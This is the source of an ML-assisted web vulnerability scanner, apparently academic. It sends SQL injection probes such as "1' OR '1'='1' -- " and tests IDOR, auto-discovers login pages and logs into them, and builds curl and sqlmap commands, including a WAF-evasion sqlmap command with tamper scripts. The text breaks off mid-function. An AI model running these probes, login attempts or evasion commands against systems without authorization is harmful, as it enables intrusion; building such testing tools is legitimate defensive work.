"""Model 2 asosidagi dinamik skaner (DAST-ML).

Ishlash tartibi — har bir aniqlanadigan zaiflik uchun uchta javob yig'iladi:
  base  — zararsiz (benign) qiymat bilan,
  probe — tekshiruv qiymati bilan,
  alt   — nazorat (control) qiymati bilan,
so'ng `features.dynamic_vector` orqali belgilar hisoblanib, Model 2 anomaliyani
tasniflaydi. Skaner faqat KUZATADI va XABAR BERADI: ma'lumotni o'zgartirmaydi,
o'chirmaydi va nishon ilovadan tashqariga chiqmaydi. Ruxsatsiz tizimlarga
qo'llash taqiqlanadi (pastdagi --i-have-authorization bayrog'iga qarang).
"""
import re
import time
from urllib.parse import parse_qs, urlencode, urljoin, urlparse

import requests

from . import TITLE_UZ
from .models import DynamicModel
from .report import Finding, ScanResult

TITLE_SQLI = TITLE_UZ["sqli"]

# Nazorat qiymatlari — bular "to'g'ri/noto'g'ri" javob farqini o'lchash uchun,
# hujum emas; skaner natijaviy javoblar tuzilmasini solishtiradi.
# Mantiqiy (boolean) zondlar — turli kontekstlarni (oddiy tenglik va LIKE '%..%' o'rami)
# qoplash uchun izoh bilan yakunlanadi, shunda rost/yolg'on javoblar farqi ko'rinadi.
SQLI_TRUE = "1' OR '1'='1' -- "    # mantiqan rost shart
SQLI_FALSE = "1' AND '1'='2' -- "  # mantiqan yolg'on shart (nazorat)
SQLI_QUOTE = "1'"                  # sintaktik buzilish (xato belgisini qidirish)
BENIGN = "1"

# DEFAULT_LOGINS endi wordlists/default_creds.txt da boshqariladi
# (vulnscan.wordlists.build_candidates() orqali yuklanaди)

DEFAULT_HEADERS = {"User-Agent": "VulnScan-ML/1.0 (academic DAST scanner)"}


class Target:
    def __init__(self, base_url, timeout=8, delay=0.0):
        self.base_url = base_url.rstrip("/")
        self.timeout = timeout
        self.delay = delay
        self.s = requests.Session()
        self.s.headers.update(DEFAULT_HEADERS)
        self.landing = None  # login'dan keyingi qo'nish sahifasi (crawl urug'i)
        self._meta_csrf = {}  # <meta name=csrf-token> dan olingan header(lar)

    # Angular/Laravel/axios kabi SPA'lar CSRF tokenni XSRF-TOKEN cookie'sidan olib
    # X-XSRF-TOKEN sarlavhasida yuboradi. Buni avtomatik takrorlaymiz (universal CSRF).
    def _csrf_headers(self):
        h = dict(self._meta_csrf)
        try:
            from urllib.parse import unquote
            for c in self.s.cookies:
                n = c.name.lower()
                if n == "xsrf-token":
                    h.setdefault("X-XSRF-TOKEN", unquote(c.value))
                elif n in ("csrf-token", "csrftoken", "_csrf"):
                    h.setdefault("X-CSRF-TOKEN", unquote(c.value))
        except Exception:  # noqa: BLE001
            pass
        return h

    def note_meta_csrf(self, html):
        """HTML'dagi <meta name=csrf-token content=...> ni header sifatida saqlaydi."""
        m = re.search(r"""<meta[^>]+name=["'](?:csrf-token|_token|csrf_token)["'][^>]+"""
                      r"""content=["']([^"']+)["']""", html or "", re.I)
        if m:
            self._meta_csrf["X-CSRF-TOKEN"] = m.group(1)

    def _mh(self, kw):
        """Foydalanuvchi bergan headerlarga CSRF sarlavhalarini qo'shadi."""
        merged = self._csrf_headers()
        if kw.get("headers"):
            merged.update(kw["headers"])
        if merged:
            kw["headers"] = merged
        return kw

    def get(self, url, **kw):
        if self.delay:
            time.sleep(self.delay)
        t0 = time.time()
        r = self.s.get(url, timeout=self.timeout, allow_redirects=False, **self._mh(kw))
        try:
            self.note_meta_csrf(r.text)
        except Exception:  # noqa: BLE001
            pass
        return r, time.time() - t0

    def post(self, url, data, **kw):
        if self.delay:
            time.sleep(self.delay)
        t0 = time.time()
        r = self.s.post(url, data=data, timeout=self.timeout, allow_redirects=False, **self._mh(kw))
        return r, time.time() - t0

    def send(self, method, url, **kw):
        """Umumiy so'rov (har xil injektsiya nuqtasi uchun): headers/json/data/params."""
        if self.delay:
            time.sleep(self.delay)
        t0 = time.time()
        r = self.s.request(method.upper(), url, timeout=self.timeout, allow_redirects=False, **self._mh(kw))
        return r, time.time() - t0

    def set_cookies(self, cookie_str):
        """'a=b; c=d' ko'rinishidagi cookie'larni sessiyaga qo'shadi (login ortidagi crawl uchun)."""
        for part in (cookie_str or "").split(";"):
            if "=" in part:
                k, v = part.split("=", 1)
                self.s.cookies.set(k.strip(), v.strip())

    def login(self, login_url, user_field, pass_field, user, pw):
        """Login qilib, sessiya cookie'sini saqlaydi. (ok, xabar) qaytaradi."""
        full = urljoin(self.base_url + "/", login_url.lstrip("/")) if not login_url.startswith("http") else login_url
        # Login sahifasidan yashirin maydonlar (CSRF token) va haqiqiy action/field'larни olamiz
        action, hidden, uf, pf = fetch_login_form(self, full)
        data = dict(hidden or {})
        data[uf or user_field] = user
        data[pf or pass_field] = pw
        try:
            r = self.s.post(action or full, data=data,
                            timeout=self.timeout, allow_redirects=True)
            # CSRF xatosi — tokenni yangilab qayta urinamiz
            if r.status_code in (403, 419) or CSRF_FAIL_RE.search(r.text[:2000] or ""):
                action, hidden, uf, pf = fetch_login_form(self, full)
                data = dict(hidden or {})
                data[uf or user_field] = user
                data[pf or pass_field] = pw
                r = self.s.post(action or full, data=data, timeout=self.timeout, allow_redirects=True)
        except requests.RequestException as e:
            return False, f"login so'rovi xato: {e}"
        has_cookie = bool(self.s.cookies)
        from .features import FAIL_RE, SUCCESS_RE
        ok = has_cookie or bool(SUCCESS_RE.search(r.text)) or (r.status_code in (301, 302, 303)) \
            or not FAIL_RE.search(r.text)
        # login'dan keyingi qo'nish sahifasi (masalan /dashboard) — crawl uchun urug'
        try:
            if ok and urlparse(r.url).path not in ("", "/", urlparse(full).path):
                self.landing = r.url
        except Exception:  # noqa: BLE001
            pass
        return ok, ("sessiya ochildi" if has_cookie else f"javob status {r.status_code}")


def build_injector(tgt, url, ep):
    """Berilgan nuqtaга (query/body/header/json/path) `value` joylaydigan funksiya qaytaradi.
    inject(value) -> (javob_matni, status, vaqt). ep: {where, param, method, params, headers}."""
    where = ep.get("where", "query")
    param = ep.get("param", ep.get("user", "id"))
    method = ep.get("method", "POST" if where in ("body", "json") else "GET").upper()
    base_params = dict(ep.get("params", {}))
    base_headers = dict(ep.get("headers", {}))
    path_seg = ep.get("path_segment")  # path injektsiya uchun asl segment qiymati

    def inject(value):
        try:
            if where == "query":
                r, dt = tgt.send(method, _set_param(url, param, value),
                                 data=base_params or None, headers=base_headers or None)
            elif where == "body":
                data = dict(base_params); data[param] = value
                r, dt = tgt.send("POST", url, data=data, headers=base_headers or None)
            elif where == "json":
                js = dict(base_params); js[param] = value
                r, dt = tgt.send("POST", url, json=js, headers=base_headers or None)
            elif where == "header":
                headers = dict(base_headers); headers[param] = value
                r, dt = tgt.send(method, url, headers=headers)
            elif where == "path":
                injected_url = _set_path_id(url, path_seg or param, value)
                r, dt = tgt.send(method, injected_url, headers=base_headers or None)
            else:
                r, dt = tgt.get(_set_param(url, param, value))
            return r.text, r.status_code, dt
        except Exception:  # noqa: BLE001
            return "", 0, 0.0

    return inject


def _set_param(url, name, value):
    u = urlparse(url)
    q = parse_qs(u.query, keep_blank_values=True)
    q[name] = [value]
    return u._replace(query=urlencode(q, doseq=True)).geturl()


def _set_path_id(url, old_id, new_id):
    """URL yo'lidagi old_id segmentini new_id ga almashtiradi (/users/5 -> /users/6).
    So'z va raqam segmentlarini teng darajada qo'llab-quvvatlaydi."""
    u = urlparse(url)
    segs = u.path.split("/")
    old_s = str(old_id)
    # 1) Aniq moslik — oxiridan qidirish (eng to'g'ri usul)
    for i in range(len(segs) - 1, -1, -1):
        if segs[i] == old_s:
            segs[i] = str(new_id)
            return u._replace(path="/".join(segs)).geturl()
    # 2) old_id topilmasa — oxirgi segment (raqam yoki so'z) ga inject
    # Bu PHP path-info uchun muhim: /auth.php/profile da "profile" topilmasa
    # oxirgi segmentni almashtiramiz
    for i in range(len(segs) - 1, -1, -1):
        if segs[i] and not segs[i].startswith("."):
            segs[i] = str(new_id)
            return u._replace(path="/".join(segs)).geturl()
    return url


def build_idor_fetch(tgt, url, ep, own_id):
    """IDOR uchun: berilgan id qiymati bilan to'liq javob (Response) qaytaruvchi funksiya.
       where: query (default) | path | body | json | header."""
    where = ep.get("where", "query")
    param = ep.get("param", "id")
    base_params = dict(ep.get("params", {}))
    base_headers = dict(ep.get("headers", {}))
    method = ep.get("method", "GET").upper()

    def fetch(value):
        try:
            if where == "path":
                r, _ = tgt.send(method, _set_path_id(url, own_id, value), headers=base_headers or None)
            elif where == "body":
                data = dict(base_params); data[param] = value
                r, _ = tgt.send("POST", url, data=data, headers=base_headers or None)
            elif where == "json":
                js = dict(base_params); js[param] = value
                r, _ = tgt.send("POST", url, json=js, headers=base_headers or None)
            elif where == "header":
                headers = dict(base_headers); headers[param] = str(value)
                r, _ = tgt.send(method, url, headers=headers)
            else:
                r, _ = tgt.send(method, _set_param(url, param, str(value)), headers=base_headers or None)
            return r
        except Exception:  # noqa: BLE001
            return None

    return fetch


def _had_new_cookie(resp):
    return bool(resp.cookies) or "set-cookie" in {k.lower() for k in resp.headers}


def _cookie_header(tgt):
    """Joriy sessiya cookie'larini 'a=b; c=d' satri sifatida qaytaradi (PoC uchun)."""
    try:
        parts = [f"{c.name}={c.value}" for c in tgt.s.cookies]
        return "; ".join(parts) if parts else None
    except Exception:  # noqa: BLE001
        return None


def _poc_curl(url, ep, payload="1' OR '1'='1' -- ", cookie=None):
    """Tasdiqlangan SQLi uchun takrorlash (reproduction) curl buyrug'i.
       cookie berilsa — login ortidagi sahifa uchun sessiya qo'shiladi (-b)."""
    where = ep.get("where", "query")
    param = ep.get("param", "id")
    import shlex
    pv = payload
    c = f" -b {shlex.quote(cookie)}" if cookie else ""
    if where == "query":
        return f"curl -G {shlex.quote(url)}{c} --data-urlencode {shlex.quote(param + '=' + pv)}"
    if where == "body":
        return f"curl {shlex.quote(url)}{c} --data-urlencode {shlex.quote(param + '=' + pv)}"
    if where == "json":
        import json as _j
        return f"curl {shlex.quote(url)}{c} -H 'Content-Type: application/json' -d {shlex.quote(_j.dumps({param: pv}))}"
    if where == "header":
        return f"curl {shlex.quote(url)}{c} -H {shlex.quote(param + ': ' + pv)}"
    if where == "path":
        # yo'ldagi son segmentni payload bilan almashtirish
        injected = _set_path_id(url, ep.get("path_segment", param), pv)
        return f"curl {shlex.quote(injected)}{c}"
    return f"curl {shlex.quote(url)}{c}"


def _sqlmap_cmd(url, ep, cookie=None):
    """Tasdiqlashni mustaqil o'tkazish uchun tayyor sqlmap buyrug'i (injektsiya nuqtasiga mos).
       cookie berilsa — sessiya --cookie orqali uzatiladi (login ortidagi sahifa uchun)."""
    import shlex
    where = ep.get("where", "query")
    param = ep.get("param", "id")
    base = "sqlmap --batch --level=1 --risk=1"
    c = f" --cookie={shlex.quote(cookie)}" if cookie else ""
    if where == "query":
        return f"{base} -u {shlex.quote(url + ('&' if '?' in url else '?') + param + '=1')} -p {shlex.quote(param)}{c}"
    if where == "body":
        return f"{base} -u {shlex.quote(url)} --data {shlex.quote(param + '=1')} -p {shlex.quote(param)}{c}"
    if where == "json":
        return f"{base} -u {shlex.quote(url)} --data {shlex.quote('{\"' + param + '\":\"1*\"}')}{c}"
    if where == "header":
        return f"{base} -u {shlex.quote(url)} --headers {shlex.quote(param + ': 1*')}{c}"
    if where == "path":
        # yo'ldagi son segmentni * bilan belgilash — sqlmap uni injektsiya nuqtasi deb taniydi
        injected = _set_path_id(url, ep.get("path_segment", param), "1*")
        return f"{base} -u {shlex.quote(injected)}{c}"
    return f"{base} -u {shlex.quote(url)}{c}"


def _sqlmap_tamper_cmd(url, ep, tampers, cookie=None):
    """WAF aniqlanganda bypass uchun tamper'lar bilan sqlmap buyrug'i (evaziya bayroqlari bilan)."""
    import shlex
    where = ep.get("where", "query")
    param = ep.get("param", "id")
    tstr = ",".join(tampers) if tampers else "space2comment,between,randomcase,charencode"
    # kuchliroq daraja + random-agent + tamper + kechikish — WAF'ni chetlab o'tish uchun
    base = (f"sqlmap --batch --level=5 --risk=3 --random-agent "
            f"--tamper={shlex.quote(tstr)} --delay=1")
    c = f" --cookie={shlex.quote(cookie)}" if cookie else ""
    if where == "query":
        return f"{base} -u {shlex.quote(url + ('&' if '?' in url else '?') + param + '=1')} -p {shlex.quote(param)}{c}"
    if where == "body":
        return f"{base} -u {shlex.quote(url)} --data {shlex.quote(param + '=1')} -p {shlex.quote(param)}{c}"
    if where == "json":
        return f"{base} -u {shlex.quote(url)} --data {shlex.quote('{\"' + param + '\":\"1*\"}')}{c}"
    if where == "header":
        return f"{base} -u {shlex.quote(url)} --headers {shlex.quote(param + ': 1*')}{c}"
    if where == "path":
        injected = _set_path_id(url, ep.get("path_segment", param), "1*")
        return f"{base} -u {shlex.quote(injected)}{c}"
    return f"{base} -u {shlex.quote(url)}{c}"


def sqlmap_crawl_cmd(base_url, depth=2):
    """Butun saytni sqlmap bilan kezib (spider) tekshirish buyrug'i — chuqur, mustaqil tasdiqlash."""
    import shlex
    return (f"sqlmap -u {shlex.quote(base_url)} --crawl={depth} --forms --batch "
            f"--level=1 --risk=1 --random-agent")


def run_sqlmap_crawl(base_url, depth=2, timeout=600):
    """sqlmap --crawl ni ishga tushiradi (sekin). Natija: (ok, qisqa_xulosa)."""
    import shutil
    import subprocess
    if not shutil.which("sqlmap"):
        return False, "sqlmap o'rnatilmagan (pip install sqlmap)"
    cmd = ["sqlmap", "-u", base_url, f"--crawl={depth}", "--forms", "--batch",
           "--level=1", "--risk=1", "--random-agent"]
    try:
        out = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout).stdout
    except (subprocess.SubprocessError, OSError) as e:
        return False, f"sqlmap xatosi: {e}"
    vuln_lines = [ln.strip() for ln in out.splitlines()
                  if ("is vulnerable" in ln or "Parameter:" in ln or "back-end DBMS" in ln)]
    return (bool(vuln_lines), "\n".join(vuln_lines) if vuln_lines else "sqlmap crawl: zaiflik topilmadi")


# --------------------------------------------------------------- SQLi
def check_sqli(tgt: Target, url, param, model, classes, res: ScanResult, threshold,
               verify=True, use_sqlmap=False, ep=None):
    ep = dict(ep or {}); ep.setdefault("param", param); ep.setdefault("where", "query")
    where = ep.get("where", "query")
    inject = build_injector(tgt, url, ep)
    # Bazaviy/rost/yolg'on/buzuq zondlar — injektsiya nuqtasiga mos
    base_body, base_status, base_t = inject(BENIGN)
    true_body, true_status, true_t = inject(SQLI_TRUE)
    false_body, _, _ = inject(SQLI_FALSE)
    quote_body, _, _ = inject(SQLI_QUOTE)
    obs = {"probe_type": "sqli",
           "base_body": base_body, "base_status": base_status, "base_time": base_t,
           "probe_body": true_body, "probe_status": true_status, "probe_time": true_t,
           "alt_body": false_body, "error_body": quote_body,
           "new_cookie": False, "redirect": False, "foreign_marker": False}
    # 1) ML bashorati (Model 2)
    pr = model.predict_proba([obs])[0]
    classes_l = list(classes)
    ml_prob = float(pr[classes_l.index("sqli")]) if "sqli" in classes_l else 0.0
    ml_flag = (int(pr.argmax()) == classes_l.index("sqli")) and ml_prob >= threshold if "sqli" in classes_l else False

    # 2) Mustaqil, deterministik texnikalar bilan tasdiqlash (+ DBMS/WAF)
    v = {"confirmed": False, "techniques": [], "count": 0, "dbms": None, "waf": False}
    if verify:
        try:
            from .sqli_verify import verify_sqli
            v = verify_sqli(inject, use_sqlmap=use_sqlmap,
                            sqlmap_args=(url, param) if where == "query" else None)
        except Exception as e:  # noqa: BLE001
            res.log.append(f"sqli tasdiqlash xatosi: {e}")

    # 3) Yakuniy qaror: biror usul tasdiqlasa YOKI ML belgilasa — zaiflik bor
    if not (v["confirmed"] or ml_flag):
        return

    loc_label = {"query": "query", "body": "POST tana", "json": "JSON tana",
                 "header": "HTTP sarlavha", "path": "URL yo'l segmenti"}.get(where, where)
    details = {"ehtimolliklar": {c: round(float(p), 3) for c, p in zip(classes, pr)},
               "ML ishonch (sqli)": round(ml_prob, 3),
               "injektsiya nuqtasi": f"{loc_label} parametri '{param}'"}
    try:
        from .explain import explain_dynamic, reason_text
        _, top = explain_dynamic(model, obs)
        details["sabab (eng ta'sirli belgilar)"] = reason_text(top)
    except Exception:  # noqa: BLE001
        pass
    if v.get("dbms"):
        details["DBMS (aniqlangan)"] = v["dbms"]
    _ck = _cookie_header(tgt)
    if v.get("waf"):
        wn = v.get("waf_name") or "noma'lum"
        details["WAF/filtr"] = f"⚠️ WAF/filtr aniqlandi ({wn}) — payload bloklanishi mumkin"
        tampers = v.get("tampers") or []
        if tampers:
            details["WAF bypass (sqlmap tamper)"] = _sqlmap_tamper_cmd(url, ep, tampers, cookie=_ck)
            details["tavsiya etilgan tamperlar"] = ", ".join(tampers)
    details["PoC (curl)"] = _poc_curl(url, ep, cookie=_ck)
    details["Tekshirish (sqlmap)"] = _sqlmap_cmd(url, ep, cookie=_ck)
    if _ck:
        details["eslatma"] = "Bu sahifa login ORTIDA — PoC/sqlmap buyruqlariga sessiya cookie qo'shildi (-b / --cookie)."

    if v["confirmed"]:
        names = ", ".join(n for n, _ in v["techniques"])
        dbms = f" · DBMS: {v['dbms']}" if v.get("dbms") else ""
        title = f"{TITLE_SQLI} — TASDIQLANGAN ({v['count']} usul){dbms}"
        details["tasdiqlash"] = f"✅ Tasdiqlandi ({names})" + ("" if ml_flag else "  [ML belgilamagan — tasdiqlash topdi]")
        details["tasdiqlash tafsiloti"] = [f"{n}: {d}" for n, d in v["techniques"]]
        conf = 0.99
    else:
        title = f"{TITLE_SQLI} — ML shubhasi (tasdiqlanmagan)"
        details["tasdiqlash"] = "⚠️ ML shubha qildi, lekin deterministik texnikalar tasdiqlamadi"
        conf = ml_prob

    finding = Finding("sqli", f"{url} [{loc_label}={param}]",
                      f"'{SQLI_TRUE}' vs '{SQLI_FALSE}' javoblari farqi / SQL xato belgilari",
                      conf, "Model 2 (Dinamik) + ko'p-texnikali tasdiqlash", details)
    finding.title = title
    res.findings.append(finding)


INPUT_RE = re.compile(r"<input\b[^>]*>", re.I)
ATTR_RE = re.compile(r"""(\w+)\s*=\s*["']?([^"'\s>]+)""")


def _input_attrs(tag):
    return {k.lower(): v for k, v in ATTR_RE.findall(tag)}


def detect_login_fields(tgt, login_url, user_field, pass_field, res=None):
    """Login sahifasidan parol va login maydonlari nomini avtomatik aniqlaydi.
    Topa olmasa, berilgan qiymatlarни qaytaradi."""
    try:
        r, _ = tgt.get(login_url)
        html = r.text
    except Exception:  # noqa: BLE001
        return user_field, pass_field
    inputs = [_input_attrs(t) for t in INPUT_RE.findall(html)]
    pwd = next((a.get("name") for a in inputs if a.get("type", "").lower() == "password" and a.get("name")), None)
    # login maydoni: nomi user/email/login ga o'xshash, yoki paroldан oldingi matn/email maydoni
    hint = re.compile(r"(user|email|login|phone|account|uname)", re.I)
    usr = next((a.get("name") for a in inputs if a.get("name") and hint.search(a.get("name", ""))
                and a.get("type", "text").lower() in ("text", "email", "tel", "")), None)
    if not usr:
        usr = next((a.get("name") for a in inputs if a.get("name")
                    and a.get("type", "text").lower() in ("text", "email", "tel", "")), None)
    du, dp = usr or user_field, pwd or pass_field
    if res is not None and (du != user_field or dp != pass_field):
        res.log.append(f"login maydonlari avtomatik aniqlandi: user='{du}', pass='{dp}'")
    return du, dp


LOGIN_PATHS = ["/login", "/signin", "/sign-in", "/log-in", "/admin", "/admin/login",
               "/auth/login", "/auth", "/account/login", "/accounts/login/", "/users/sign_in",
               "/user/login", "/session/new", "/administrator", "/wp-login.php", "/api/login",
               "/panel", "/panel/login", "/cp", "/manage", "/kirish", "/tizim",
               "/dashboard", "/dashboard/login", "/cms", "/cms/login"]
LINK_HREF_RE = re.compile(r"""<a\b[^>]*href\s*=\s*["']([^"'#>]+)["'][^>]*>(.*?)</a>""", re.I | re.S)


def _has_password_form(html):
    return any(_input_attrs(t).get("type", "").lower() == "password" for t in INPUT_RE.findall(html))


def discover_login(tgt, progress=None):
    """Login sahifasini avtomatik topadi. Topilgan nisbiy yo'lni (masalan '/login') qaytaradi."""
    base = tgt.base_url + "/"
    # 1) Bosh sahifaning o'zida parol formasi bormi
    try:
        r = tgt.s.get(base, timeout=tgt.timeout, allow_redirects=True)
        final_url = r.url
        # Agar bosh sahifa login sahifasiga redirect qilsa — shu sahifani qaytaramiz
        if r.history and _has_password_form(r.text):
            redir_path = urlparse(final_url).path or "/"
            if redir_path != "/":
                if progress:
                    progress(f"bosh sahifa login'ga redirect qildi: {redir_path}")
                return redir_path
        if _has_password_form(r.text):
            return "/"
        home_html = r.text
    except Exception:  # noqa: BLE001
        home_html = ""
    # 2) Umumiy login yo'llarini sinab ko'rish
    for path in LOGIN_PATHS:
        try:
            rr = tgt.s.get(urljoin(base, path.lstrip("/")), timeout=tgt.timeout, allow_redirects=True)
            if rr.status_code < 400 and _has_password_form(rr.text):
                if progress:
                    progress(f"login sahifasi topildi: {path}")
                return path
        except Exception:  # noqa: BLE001
            continue
    # 3) Bosh sahifadagi "login/signin/kirish/admin/panel" havolalarini kuzatish
    for href, text in LINK_HREF_RE.findall(home_html):
        if re.search(r"(log\s*-?in|sign\s*-?in|kirish|admin|panel|tizim|dashboard)", href + " " + text, re.I):
            try:
                rr = tgt.s.get(urljoin(base, href), timeout=tgt.timeout, allow_redirects=True)
                if rr.status_code < 400 and _has_password_form(rr.text):
                    from urllib.parse import urlparse as _up
                    p = _up(rr.url).path or href
                    if progress:
                        progress(f"login sahifasi topildi (havola orqali): {p}")
                    return p
            except Exception:  # noqa: BLE001
                continue
    return None


FORM_RE = re.compile(r"<form\b([^>]*)>(.*?)</form>", re.I | re.S)
FORM_ATTR_RE = re.compile(r"""(action|method)\s*=\s*["']?([^"'\s>]+)""", re.I)

# CSRF/anti-forgery va boshqa muvaffaqiyatsizlik belgilari (login POST'dagi yashirin maydonlar uchun)
CSRF_FAIL_RE = re.compile(r"(csrf|xsrf|token|authenticity|nonce|_token).{0,40}"
                          r"(mismatch|invalid|expired|missing|required|error)|419|page expired", re.I)


def _pick_password_form(html):
    """HTML'dan parol maydoni bo'lgan <form> ni tanlaydi. (form_attrs, form_inner) qaytaradi."""
    for attrs, inner in FORM_RE.findall(html or ""):
        if any(_input_attrs(t).get("type", "").lower() == "password" for t in INPUT_RE.findall(inner)):
            return attrs, inner
    # topilmasa — birinchi forma yoki butun sahifa
    m = FORM_RE.search(html or "")
    return (m.group(1), m.group(2)) if m else ("", html or "")


def fetch_login_form(tgt, login_url):
    """Login sahifasini olib: (action_url, hidden_fields, user_field, pass_field) qaytaradi.
       hidden_fields — CSRF token va boshqa barcha yashirin inputlar (login'ni POST qilishда zarur)."""
    try:
        r, _ = tgt.get(login_url)
        html, final_url = r.text, r.url
    except Exception:  # noqa: BLE001
        return login_url, {}, None, None
    attrs, inner = _pick_password_form(html)
    inputs = [_input_attrs(t) for t in INPUT_RE.findall(inner)]
    hidden, pf, uf = {}, None, None
    for a in inputs:
        name = a.get("name")
        typ = a.get("type", "text").lower()
        if not name:
            continue
        if typ == "hidden":
            hidden[name] = a.get("value", "")
        elif typ == "password" and not pf:
            pf = name
    # Parol maydoni topilmasa — nomi password/pass/parol/pwd ga o'xshash inputni qidirish
    if not pf:
        pw_hint = re.compile(r"(pass|pwd|parol|passwd|pword|j_password|secret)", re.I)
        pf = next((a.get("name") for a in inputs if a.get("name") and pw_hint.search(a.get("name", ""))
                   and a.get("type", "").lower() != "hidden"), None)
    # <select>/checkbox kabi boshqa yashirin holatlarni ham qamrab olish uchun — matn/email maydoni
    hint = re.compile(r"(user|email|login|phone|account|uname|j_username|identifier|nick)", re.I)
    uf = next((a.get("name") for a in inputs if a.get("name") and hint.search(a.get("name", ""))
               and a.get("type", "text").lower() in ("text", "email", "tel", "")), None)
    if not uf:
        uf = next((a.get("name") for a in inputs if a.get("name")
                   and a.get("type", "text").lower() in ("text", "email", "tel", "")), None)
    # Hali ham topilmasa — type ko'rsatilmagan inputlarni tekshirish (ba'zi frameworklar type yozmaydi)
    if not uf:
        uf = next((a.get("name") for a in inputs if a.get("name") and hint.search(a.get("name", ""))
                   and a.get("type", "") == ""), None)
    action = None
    if attrs:
        m = re.search(r"""action\s*=\s*["']([^"']*)["']""", attrs, re.I)
        if m:
            action = m.group(1)
    action_url = urljoin(final_url, action) if action else final_url
    return action_url, hidden, uf, pf


JSON_LOGIN_PATHS = ["/api/login", "/api/auth/login", "/api/v1/login", "/api/v1/auth/login",
                    "/api/auth", "/api/signin", "/api/account/login", "/api/users/login",
                    "/api/user/login", "/auth/login", "/api/token", "/api/session",
                    "/login", "/api/authenticate", "/api/v1/auth",
                    # PHP uslubidagi login yo'llari
                    "/api/auth.php", "/auth.php", "/login.php", "/admin/auth.php",
                    "/ajax/login", "/ajax/auth", "/process_login", "/do_login",
                    # CMS va panel login'lari
                    "/admin/api/login", "/panel/api/login", "/cms/api/login",
                    "/api/admin/login", "/api/panel/login"]


JS_SRC_RE = re.compile(r"""<script[^>]+src\s*=\s*["']([^"']+)["']""", re.I)
INLINE_JS_RE = re.compile(r"<script[^>]*>(.*?)</script>", re.I | re.S)
EP_HINT_RE = re.compile(r"""["'](/[A-Za-z0-9_./?=-]*(?:login|auth|signin|sign_in|authenticate|"""
                        r"""session|token|account/login|users?/login|do_login|process_login|"""
                        r"""kirish|panel|admin)[A-Za-z0-9_./?=-]*)["']""", re.I)
FIELD_HINT_RE = re.compile(r"""["'](username|user_?name|user|login|email|e_?mail|phone|tel|account|"""
                           r"""uname|j_username|identifier|password|pass|passwd|parol|pwd|pword)["']""", re.I)
PW_FIELD_RE = re.compile(r"(pass|pwd|pword|parol|passwd)", re.I)
# fetch()/axios/$.ajax/XHR.open ichidagi URL'ni ajratib olish (endpoint nomi qanday bo'lsa ham)
FETCH_URL_RE = re.compile(
    r"""(?:fetch|axios\.post|axios\.get|axios|\$\.ajax|\$\.post|XMLHttpRequest[^;]{0,80}?\.open|url\s*:)"""
    r"""\s*\(?\s*(?:["'`])([^"'`\s]+)(?:["'`])""", re.I)
# AJAX login so'rovlari ko'pincha shu sarlavha bilan yuboriladi (PHP: $_SERVER['HTTP_X_REQUESTED_WITH'])
AJAX_HEADERS = {"X-Requested-With": "XMLHttpRequest", "Accept": "application/json, text/plain, */*"}


BODY_KV_RE = re.compile(r"""['"]?([A-Za-z_]\w{1,30})['"]?\s*:\s*(['"])([^'"]{1,40})\2""")
APPEND_RE = re.compile(r"""\.append\(\s*(['"])([A-Za-z_]\w{1,30})\1\s*,\s*(['"])([^'"]{1,40})\3""")
# login tanasidagi dinamik (user/parol) maydonlar — doimiy "extra" sifatida olinmaydi
_DYNAMIC_KEYS = re.compile(r"(user|login|email|mail|phone|tel|account|uname|pass|pwd|parol|pword|"
                           r"ident|token|csrf|xsrf|_token)", re.I)
# header/fetch-opsiya bo'laklari — tana maydoni emas, chetlab o'tiladi
_HEADER_KEYS = {"with", "type", "requested", "accept", "authorization", "content", "cache",
                "mode", "credentials", "charset", "method", "redirect", "referrer", "x"}
_HEADER_VALS = re.compile(r"(xmlhttprequest|application/|text/|multipart|bearer|no-cache|"
                          r"same-origin|cors|utf-8|include|follow)", re.I)
# UI kutubxona config maydonlari (SweetAlert, Toastr, Bootstrap, va h.k.) — tana maydoni emas
_UI_LIB_KEYS = {"position", "timer", "toast", "icon", "title", "showconfirmbutton",
                "showclosebutton", "showdenybutton", "showcancelbutton", "allowoutsideclick",
                "confirmbutton", "cancelbuttontext", "customeclass", "animation", "timerprogressbar",
                "allowescapekey", "draggable", "backdrop", "target", "container", "returnfocus",
                "heightauto", "allowenterkey", "stoppropagation", "reversebuttons",
                # Swal.fire / jQuery UI / Bootstrap konfiguratsiya kalitlari
                "duration", "delay", "easing", "placement", "trigger", "html", "template",
                "footer", "grow", "input", "inputvalue", "inputplaceholder", "inputlabel",
                "confirmtext", "denytext", "canceltext", "closetext", "loaderhtml",
                "iconcolor", "iconhtml", "background", "color", "width",
                # ternary natijasi sifatida paydo bo'ladigan kalitlar (masalan data.success ? 'success' : 'error')
                "success", "error", "warning", "info", "question"}
_UI_LIB_VALS = re.compile(r"^(top-end|top-start|bottom-end|bottom-start|center|success|error|"
                          r"warning|info|question|none|slide|fade|pop|true|false)$", re.I)


def _extract_body_extras(blob, endpoint):
    """Login endpointiga yuborilган fetch/ajax TANASIDAGI doimiy (literal) maydonlarni ajratadi,
       masalan action:'login', type:'auth'. Dinamik (user/parol) maydonlar chetlab o'tiladi."""
    extras = {}
    name = endpoint.rsplit("/", 1)[-1] or endpoint
    pos = 0
    for _ in range(4):
        i = blob.find(name, pos)
        if i == -1:
            break
        # tana URL'dan oldin ham (const body={...}; fetch(url,...)) yoki keyin ham bo'lishi mumkin
        window = blob[max(0, i - 500):i + 700]

        def _ok(k, v):
            kl = k.lower()
            return (not _DYNAMIC_KEYS.search(k) and kl not in _HEADER_KEYS
                    and kl not in _UI_LIB_KEYS
                    and not _HEADER_VALS.search(v)
                    and not _UI_LIB_VALS.match(v)
                    and len(extras) < 6)

        for m in BODY_KV_RE.finditer(window):
            k, v = m.group(1), m.group(3)
            if _ok(k, v):
                extras.setdefault(k, v)
        for m in APPEND_RE.finditer(window):
            k, v = m.group(2), m.group(4)
            if _ok(k, v):
                extras.setdefault(k, v)
        pos = i + len(name)
    return extras


def harvest_login_hints(tgt, progress=None, max_js=8):
    """Bosh sahifa + JS bundle'larни o'qib, HAQIQIY login endpoint, maydon nomlari VA tanadagi
       doimiy maydonlarni (masalan action:'login') saytning O'Z kodidan topadi (taxmin emas).
       (endpointlar, user_keys, pass_keys, extras) qaytaradi."""
    try:
        r, _ = tgt.get(tgt.base_url + "/")
        html = r.text or ""
    except Exception:  # noqa: BLE001
        return [], [], [], {}, None
    texts = [html] + INLINE_JS_RE.findall(html)
    host = urlparse(tgt.base_url).netloc
    for src in JS_SRC_RE.findall(html)[:max_js]:
        u = urljoin(tgt.base_url + "/", src)
        if urlparse(u).netloc and urlparse(u).netloc != host:
